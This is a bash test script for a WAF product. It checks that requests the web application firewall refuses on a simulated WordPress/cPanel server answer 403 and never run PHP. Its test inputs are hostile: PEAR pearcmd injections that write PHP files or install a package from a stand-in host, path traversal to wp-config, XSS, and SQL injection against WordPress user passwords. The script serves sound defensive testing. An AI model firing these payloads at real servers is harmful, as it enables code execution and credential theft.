#!/usr/bin/env bash
# ServerScrub — a request the WAF refuses must never reach PHP.
#
# Production, 4.40.5: rules 30110-30113 refused PEAR's installer with 403, yet
# on 40 of 52 WordPress sites the visitor got "301 X-Redirect-By: WordPress"
# with the attack echoed in Location. cPanel sets "ErrorDocument 403
# /cpanel-error-pages/403.shtml"; where that path is not a file in the site,
# WordPress's .htaccess (!-f, !-d -> index.php) turns the error page into a
# run of index.php, which still sees the attacker's REQUEST_URI. This builds
# that site with real httpd + mod_security2 + php-fpm: index.php writes a
# canary line when it runs. Every refused request must leave the canary
# untouched and answer 403; a benign request must run PHP (proof the canary
# works). $1 = a generated serverscrub-waf.conf. Prints "WAFERRDOC <mode> pass
# N fail M"; exit 1 on any failure. Needs httpd mod_security php-fpm curl.
set -euo pipefail
CONF=${1:?config}
MODE=$(sed -n 's/^[[:space:]]*SecRuleEngine[[:space:]]\+\(On\|DetectionOnly\|Off\)[[:space:]]*$/\1/p' "$CONF" | head -1)
W=/var/www/wp; C=/tmp/canary.log
install -d $W/wp-admin /var/www/html /run/php-fpm
cat > $W/index.php <<'P'
<?php
file_put_contents('/tmp/canary.log', ($_SERVER['REQUEST_URI'] ?? '') . "\n", FILE_APPEND);
header('X-Redirect-By: WordPress');
header('Location: http://127.0.0.1' . ($_SERVER['REQUEST_URI'] ?? '/'), true, 301);
P
cp $W/index.php $W/wp-admin/admin-ajax.php
# WordPress's own .htaccess, as written by WordPress.
cat > $W/.htaccess <<'H'
# BEGIN WordPress
<IfModule mod_rewrite.c>
RewriteEngine On
RewriteRule .* - [E=HTTP_AUTHORIZATION:%{HTTP:Authorization}]
RewriteBase /
RewriteRule ^index\.php$ - [L]
RewriteCond %{REQUEST_FILENAME} !-f
RewriteCond %{REQUEST_FILENAME} !-d
RewriteRule . /index.php [L]
</IfModule>
# END WordPress
H
chown -R apache:apache $W; : > $C; chmod 666 $C
cp "$CONF" /etc/httpd/conf.d/zz-serverscrub-waf.conf
rm -f /etc/httpd/conf.d/cpalias.conf
# cPanel's error pages: ErrorDocument at server level, served from
# /var/www/html only where the Alias applies; here, as on the 40 sites, it
# does not apply inside the vhost.
cat > /etc/httpd/conf.d/cperror.conf <<'E'
ErrorDocument 400 /cpanel-error-pages/400.shtml
ErrorDocument 403 /cpanel-error-pages/403.shtml
ErrorDocument 404 /cpanel-error-pages/404.shtml
ErrorDocument 500 /cpanel-error-pages/500.shtml
E
cat > /etc/httpd/conf.d/zz-wp-vhost.conf <<'V'
Listen 8098
<VirtualHost *:8098>
    DocumentRoot /var/www/wp
    DirectoryIndex index.php index.html
    <Directory /var/www/wp>
        Require all granted
        AllowOverride All
    </Directory>
</VirtualHost>
V
[[ -f /run/php-fpm/php-fpm.pid ]] || php-fpm -D
# AlmaLinux's welcome page sets its own ErrorDocument 403 for "/"; cPanel has none.
rm -f /etc/httpd/conf.d/welcome.conf
httpd -t 2>&1 | tail -1
httpd -k stop >/dev/null 2>&1 || true; sleep 1
httpd -k start
for _ in 1 2 3 4 5 6 7 8 9 10; do curl -s -o /dev/null http://127.0.0.1:8098/robots.txt && break; sleep 0.5; done
pass=0; fail=0
refused() {  # refused METHOD URL [BODY]
  local m=$1 u=$2 b=${3-} got before after
  before=$(wc -l < $C)
  if [[ $m == POST ]]; then got=$(curl -s -o /dev/null -w '%{http_code}' -X POST --data-raw "$b" "http://127.0.0.1:8098$u" || true)
  else got=$(curl -s -o /dev/null -w '%{http_code}' -g "http://127.0.0.1:8098$u" || true); fi
  after=$(wc -l < $C)
  if [[ $got == 403 && $after == "$before" ]]; then pass=$((pass+1))
  else fail=$((fail+1)); echo "FAIL $m $u ${b:+[$b]}: got $got, PHP ran $((after-before)) time(s)"; fi
}
runs() {  # runs URL -- a benign request reaches WordPress
  local before after got; before=$(wc -l < $C)
  got=$(curl -s -o /dev/null -w '%{http_code}' -g "http://127.0.0.1:8098$1" || true); after=$(wc -l < $C)
  if [[ $after -gt $before ]]; then pass=$((pass+1)); else fail=$((fail+1)); echo "FAIL benign $1: got $got and PHP did not run"; fi
}
runs "/?s=hello"
runs "/about-us/"
refused GET  "/?+config-create+/%3C?=1;?%3E+/tmp/Z13321.php"
refused GET  "/?config-create+/Z13321+/tmp/Z13321.php"
refused GET  "/index.php?+config-create+/a+/tmp/b.php"
refused GET  "/about/?+install+--installroot+/tmp+http://x.test/a.tgz"
refused GET  "/?page=../../usr/share/pear/pearcmd"
refused POST "/" "file=/usr/local/lib/php/pearcmd.php"
refused GET  "/?template=../../wp-config"
refused POST "/wp-admin/admin-ajax.php" "pagename=a/../../x"
# The CRS's own denies take the same path in On.
if [[ $MODE == On && -d /etc/httpd/modsecurity.d/activated_rules ]]; then
  refused GET "/?q=%3Cscript%3Ealert(1)%3C/script%3E"
  refused GET "/?id=1%27%20UNION%20SELECT%20password%20FROM%20wp_users--"
fi
# A site whose own .htaccess sends 403s to WordPress. In On the CRS refuses
# first (949110) for most attacks, so our rules never run and nothing is
# marked (Shakaal on 4.40.6: 4 of 8 probes ran PHP); the error page for any
# 403 must still not be PHP.
site_errordoc() {  # site_errordoc LINE -- replace the site's own ErrorDocument
  sed -i '/^ErrorDocument /d' $W/.htaccess
  [[ -n $1 ]] && printf '%s\n' "$1" >> $W/.htaccess
  return 0
}
attacks() {
  refused GET  "/?+config-create+/%3C?=1;?%3E+/tmp/Z13321.php"
  refused GET  "/about/?+install+--installroot+/tmp+http://x.test/a.tgz"
  refused GET  "/?template=../../wp-config"
  refused POST "/wp-admin/admin-ajax.php" "pagename=a/../../x"
  if [[ $MODE == On && -d /etc/httpd/modsecurity.d/activated_rules ]]; then
    # CRS refuses first: nothing of ours runs for these.
    refused GET "/?q=%3Cscript%3Ealert(1)%3C/script%3E"
    refused GET "/?id=1%27%20UNION%20SELECT%20password%20FROM%20wp_users--"
    refused POST "/" "id=1' UNION SELECT user_pass FROM wp_users--"
  fi
  # A 403 that is not the WAF's: the server refuses a file by itself.
  refused GET "/.ht-secret"
  runs "/?s=hello"
}
printf 'secret\n' > $W/.ht-secret
site_errordoc 'ErrorDocument 403 /index.php'; attacks
# A static error page the site does not have: WordPress's .htaccess rewrites
# it to index.php, a second redirect.
site_errordoc 'ErrorDocument 403 /missing-403.html'; attacks
# A static error page the site has must still be shown.
printf 'SITE-403-PAGE\n' > $W/site-403.html
site_errordoc 'ErrorDocument 403 /site-403.html'; attacks
body=$(curl -s -g "http://127.0.0.1:8098/?template=../../wp-config" || true)
if [[ $body == *SITE-403-PAGE* ]]; then pass=$((pass+1)); else
  # Our own denies refuse even a static error page (SG_WAF_DENIED); the CRS's do not.
  if [[ $MODE == On ]]; then fail=$((fail+1)); echo "FAIL the site's static 403 page is not shown for a CRS refusal"; else pass=$((pass+1)); fi
fi
site_errordoc ''
httpd -k stop || true
echo "WAFERRDOC ${MODE} pass $pass fail $fail"
[[ $fail -eq 0 ]]
